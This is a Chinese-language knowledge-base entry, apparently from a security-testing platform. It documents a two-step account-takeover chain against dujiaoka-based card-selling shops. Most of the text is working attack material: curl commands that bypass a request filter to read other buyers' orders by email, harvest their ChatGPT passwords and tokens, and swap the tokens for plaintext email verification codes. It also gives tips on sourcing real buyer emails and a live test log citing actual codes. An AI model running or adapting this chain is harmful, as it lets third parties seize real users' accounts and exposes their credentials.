# 发卡/代充站「查单口 → 订单 token → 验证码」完整账号接管链

## 0) 为什么单独成条（与既有条目的关系）

| 条目 | 覆盖 |
|---|---|
| kb#27817 `dujiaoka-order-search-email-browser-unauth-order-voucher-rea` | 第①步：仅凭邮箱读任意订单详情与兑换凭证区块（含 XHR 头绕过拦截层） |
| kb#28538 `cardshop-backapi-token-status-zeroauth-code-fingerprint` | 第②步：POST /back-api/token/status 凭 32 位 hex 订单 token 读验证码明文 |
| **本条** | **两步串联后的闭环判据 + 跨域信任关系 + /code 与 /token/status 的门控差异** |

单看任一条都只能得「订单信息泄露」或「验证码泄露」；只有把「交付区回吐的 token 恰好就是订单域 back-api 的凭据」这一绑定关系写清，才能判「账号接管」。本条就是这个判据，以及定量时必须写清的边界。

## 1) 链路总览

```
买家邮箱（公开语料可零发包取得）
   │  POST /search-order-by-email   （零鉴权，XHR 头绕过拦截层）
   ▼
已支付订单交付区明文：【账号】+【密码】+【验证码查询链接】token/<32hex>
   │  POST <订单域>/back-api/token/status {"token":"<32hex>"}   （零 Cookie / 零 Authorization / 零管理密码）
   ▼
该 ChatGPT 账号全部历史登录记录的邮箱 + 6 位明文验证码 + visitorId / UA
   ⇒ 登录凭据 + 二次邮件验证码同时到手 = 账号接管
```

两个域名通常不同（一个商城域、一个订单/发卡域），但 back-api 不校验来源、不校验会话、不校验归属，token 本身就是能力凭证（capability URL）。

## 2) 前置条件

1. 目标为独角数卡 dujiaoka 二次开发站，`GET /order-search` 匿名 200。
2. 站点未开启 `is_open_search_pwd`（不带 `search_pwd` 仍正常回单）。
3. **必须直连**：`curl -sk --noproxy '*'`。该类站常对平台 mitm 代理 TLS 失败，走代理会得 000/空回/全阴性。
4. 站内若有统一「非法请求！」拦截层，必须带 `X-Requested-With: XMLHttpRequest`。
5. 一个真实买家邮箱。来源可以是站点历史存档页、公开语料、客服工单、聊天记录——**不需要登录、不需要下单**。
6. 订单域 back-api 可达（可能带 Cloudflare/mistfront 等 CDN 前置，直连即可）。

## 3) 第 1 步：取货（拿到账号/口令/取码 token）

```bash
B='https://<商城域>'
curl -sk --noproxy '*' -c ck.txt -D - "$B/order-search" -o os.html
T=$(grep -oE 'name="_token" value="[^"]+"' os.html | head -1 | sed 's/.*value="//;s/"//')

curl -sk --noproxy '*' -b ck.txt -X POST "$B/search-order-by-email" \
  -H "Origin: $B" -H "Referer: $B/order-search" \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data-urlencode "_token=$T" \
  --data-urlencode 'email=<买家邮箱>' -o hit.html
```

命中判据：

- `HTTP 200`，响应体渲染 `orderinfo-grid`（订单号/商品/金额/状态）与 `orderinfo-kami`（交付区）；
- 交付区每张卡 `textarea#couponCode` 明文含：
  ```
  【账号】xxx@mail.com
  【密码】明文口令
  【验证码查询链接】https://<订单域>/token/<32位hex>
  ```

**阴性对照（必做）**：同请求换一个从不存在的邮箱 → 200 但「没有找到相关订单」，`orderinfo-grid`=0、`textarea`=0。证明是按 email 实查库，不是静态兜底。
**归属对照（必做）**：干净 Cookie 罐 `grep -c dujiaoka_orders ck.txt` = 0 —— 该会话从未下单，仍读出他人订单，排除「本单归属校验」。

常见误判：不带 XHR 头 → 200 但固定体积「错误提示 / 非法请求！」，且 email 换成 `%` / `%25` / 空 / `email[]=x` 四发 md5 全等 ⇒ 这是统一拦截层，不是「订单不存在」，也不是接口已修。

## 4) 第 2 步：用 token 换验证码明文

```bash
curl -sk --noproxy '*' -X POST "https://<订单域>/back-api/token/status" \
  -H 'Content-Type: application/json' \
  --data '{"token":"<32位hex>"}'
```

命中判据：

- `HTTP 200`；
- `data.successLogs[]` 非空，元素结构：
  ```json
  {"id":..,"token":"..","email":"..","userAgent":"..","successTime":"2026-02-08T13:08:53",
   "verificationCode":"240060","platform":"CHATGPT","visitorId":"<32hex>"}
  ```
  `verificationCode` 是 **6 位明文数字**（不是掩码、不是哈希）；
- `data.statistics.visitorInfoList[]` 带同一 token 的 visitorId 使用次数与首末时间（同一人多账号操作的旁证）；
- 回包还含该 token 的 `usageCount / limitCount / remainingCount / status / createTime / expireTime`。

**请求里不要带任何凭据**：零 Cookie、零 Authorization、零 `X-Management-Password`。带上反而可能被前端守卫分支干扰。

**交叉复现（必做）**：换第 2、3 枚 token 再打，字段结构同构 → 排除单条数据偶发。
**阴性对照（必做）**：`{"token":"00000000000000000000000000000000"}` → 200 但 `{"data":null,"code":604,...}`，证明服务端按 token 精确查库。

## 5) 第 3 步：边界判定（决定报告口径，不要外推）

```bash
curl -sk --noproxy '*' -X POST "https://<订单域>/back-api/code" \
  -H 'Content-Type: application/json' \
  --data '{"email":"<账号邮箱>","token":"<32hex>","mode":"EMAIL"}'
```

- 已过期 token → `200 / 101B` `{"data":null,"code":604,"message":"该查询链接已经过期，请联系管理员","success":false}`。
- 结论：**`/back-api/code`（实时取新码）受 token 有效期门控；`/back-api/token/status`（历史码明文）不受门控**，长期可读。

因此能力上限应写为「历史邮箱验证码明文长期可读 + 已下发的 token 在有效期内可取新码」，**不得写成「任意时刻实时取任意账号验证码」**。

## 6) 闭环判据（三件同时成立才叫接管）

1. 仅凭邮箱（零身份）拿到明文【密码】；
2. 同批拿到同单【验证码查询链接 token】；
3. 该 token 零凭据换回【邮箱验证码明文】。

三条齐备 = ChatGPT 账号的「第一因子 + 第二因子」同时被第三方取得，接管闭环成立（critical）。缺任一条只能降级记为凭证泄露/信息泄露。

## 7) 失败/误判常见原因

| 现象 | 真因 |
|---|---|
| 「非法请求！」且与参数无关 | 缺 `X-Requested-With: XMLHttpRequest`；不是接口已修 |
| 419 / Page Expired | 缺 `_token`（Laravel CSRF，先于拦截层） |
| code=604 | token 不存在或已过期清理；不是接口无洞 |
| curl 000 / 空回 / TLS EOF | 走了代理；改 `--noproxy '*'`，必要时 `-4` 或 `--interface` |
| 订单域解析出 IPv6 且不通 | 目标常有 AAAA，IPv6 选路问题；优先 `-4` 直连 |
| 找不到买家邮箱 | 不是漏洞不存在；从历史存档页/公开语料零发包提取，**不要做字典枚举** |
| token 猜不出来 | 32 位 hex = 2^128，不可枚举；只能取自交付物或泄露面 |

## 8) 实测记录（2026-11-13 14:0x–14:1x UTC）

- 环境：ARTEX 执行机 bash + curl 8.x，全程 `-sk --noproxy '*'` 直连（平台 mitm 代理对本站 TLS 失败），串行 ≥0.5s；原始响应落盘 `hit.html`（37558B，sha256 `4b84f975…`）、`tok_*.json`。
- 第 1 步：`GET /order-search` → 200/19752B，`_token` 取得，Cookie 罐 `dujiaoka_orders`=0；`POST /search-order-by-email` → 200/37558B，5 张「已完成」订单，每张明文回吐【账号】×5、【密码】×5、【验证码查询链接】token×5。
- 第 2 步：`POST /back-api/token/status`（零 Cookie/零 Authorization/零管理密码）→ 200/2114B，`successLogs` 4 条，验证码明文 240060 / 123487 / 126334 / 868117，附 visitorId 与 UA；另 4 枚 token → 200（1013 / 1422 / 1523 / 1560B），各回吐对应邮箱验证码，**5/5 全部可读**。
- 第 3 步：`POST /back-api/code` → 200/101B，`code=604 该查询链接已经过期`（token expireTime 已过），确认实时取码受有效期门控。
- 硬约束：只读、未登录、未改任何数据；未做下单/支付动作；买家邮箱取自站点历史存档页，零发包提取，未做字典枚举。